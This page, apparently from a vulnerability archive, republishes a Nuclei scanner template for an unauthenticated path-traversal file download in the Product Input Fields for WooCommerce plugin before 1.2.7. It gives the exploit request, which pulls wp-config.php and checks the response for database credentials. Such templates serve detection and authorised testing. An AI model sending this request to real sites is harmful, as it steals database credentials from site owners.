---
title: 'wp-woocommerce-file-download: Product Input Fields for WooCommerce < 1.2.7 - Unauthenticated File Download'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Wp WooCommerce File Download
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-woocommerce-file-download.yaml
biupoc_url: https://poc.biu.life/ti/h2I3kmhQrEGODkmyB34dlgew_Jr9VnByQl7M273k4e1OxZ0LMY0LVk_0DWxzYLYvL3CbYdHsIx3jfAg6rtUnW7c8Td0XwYzG_g9l-kGf5PeCgC0tglCpUdrN_jWU8at6emICXrNwR2wg6rExsVt1-dr-Qb57
references:
- https://wpscan.com/vulnerability/15f345e6-fc53-4bac-bc5a-de898181ea74/
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=33726
- https://pentest-tools.com/vulnerabilities-exploits/product-input-fields-for-woocommerce-127-unauthenticated-file-download_25853
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-product-input-fields-for-woocommerce-arbitrary-file-download-1-2-6
- https://github.com/TycheSoftwares/product-input-fields-for-woocommerce
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/product-input-fields-for-woocommerce
---

# wp-woocommerce-file-download: Product Input Fields for WooCommerce < 1.2.7 - Unauthenticated File Download

> 数据来源：[BiuPoC](https://poc.biu.life/ti/h2I3kmhQrEGODkmyB34dlgew_Jr9VnByQl7M273k4e1OxZ0LMY0LVk_0DWxzYLYvL3CbYdHsIx3jfAg6rtUnW7c8Td0XwYzG_g9l-kGf5PeCgC0tglCpUdrN_jWU8at6emICXrNwR2wg6rExsVt1-dr-Qb57) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wp WooCommerce File Download
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress WooCommerce < 1.2.7 is susceptible to file download vulnerabilities. The lack of authorization checks in the handle_downloads() function hooked to admin_init() could allow unauthenticated users to download arbitrary files from the blog using a path traversal payload.

## PoC

```yaml
id: wp-woocommerce-file-download

info:
  name: Product Input Fields for WooCommerce < 1.2.7 - Unauthenticated File Download
  author: 0x_Akoko
  severity: high
  description: |
    WordPress WooCommerce < 1.2.7 is susceptible to file download vulnerabilities. The lack of authorization checks in the handle_downloads() function hooked to admin_init() could allow unauthenticated users to download arbitrary files from the blog using a path traversal payload.
  reference:
    - https://wpscan.com/vulnerability/15f345e6-fc53-4bac-bc5a-de898181ea74
    - https://blog.nintechnet.com/high-severity-vulnerability-fixed-in-product-input-fields-for-woocommerce/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: wordpress,woocommerce,lfi,wp-plugin,wp,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-admin/admin-post.php?alg_wc_pif_download_file=../../../../../wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 490a00463044022034a4fa0d5d22ef722b481133664a33eb2b8c59eb4206b0dffe10685268c656f702203038c3e6159e5b171fdc24c1a61a6defc352312557fe1edab71667e840af4fe7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-woocommerce-file-download-product-input-fields-for-woocommerce-1-2-7-unauthenticated-fi.yaml`](../../pocs/2025/2025_wp-woocommerce-file-download-product-input-fields-for-woocommerce-1-2-7-unauthenticated-fi.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-woocommerce-file-download.yaml
- https://wpscan.com/vulnerability/15f345e6-fc53-4bac-bc5a-de898181ea74/
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=33726
- https://pentest-tools.com/vulnerabilities-exploits/product-input-fields-for-woocommerce-127-unauthenticated-file-download_25853
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-product-input-fields-for-woocommerce-arbitrary-file-download-1-2-6
- https://github.com/TycheSoftwares/product-input-fields-for-woocommerce
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/product-input-fields-for-woocommerce
